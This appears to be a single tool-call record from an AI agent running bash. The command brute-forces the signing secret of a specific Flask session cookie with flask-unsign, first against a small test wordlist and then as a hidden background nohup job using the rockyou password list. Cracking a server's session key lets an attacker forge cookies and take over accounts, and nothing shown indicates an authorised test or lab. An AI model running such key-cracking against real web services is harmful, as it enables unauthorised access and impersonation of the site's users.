# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"printf 'secret\\nsecret_key\\n123456\\npassword\\n' \u003e /tmp/wl_test.txt; flask-unsign --wordlist /tmp/wl_test.txt --unsign --cookie 'eyJ1c2VyX2lkIjoiMTAwMzIifQ.aw4jeg.MvtsTWiFNVFDnNzBZ8MtRNuNB7Q' 2\u003e\u00261 | tail -2; flask-unsign --version; nohup flask-unsign --wordlist /tmp/rockyou.txt --unsign --cookie 'eyJ1c2VyX2lkIjoiMTAwMzIifQ.aw4jeg.MvtsTWiFNVFDnNzBZ8MtRNuNB7Q' \u003e /tmp/crack_full.log 2\u003e\u00261 \u0026 echo bg_started_$!","timeout":20},"identifier":"validate_crack_and_bg"}
```

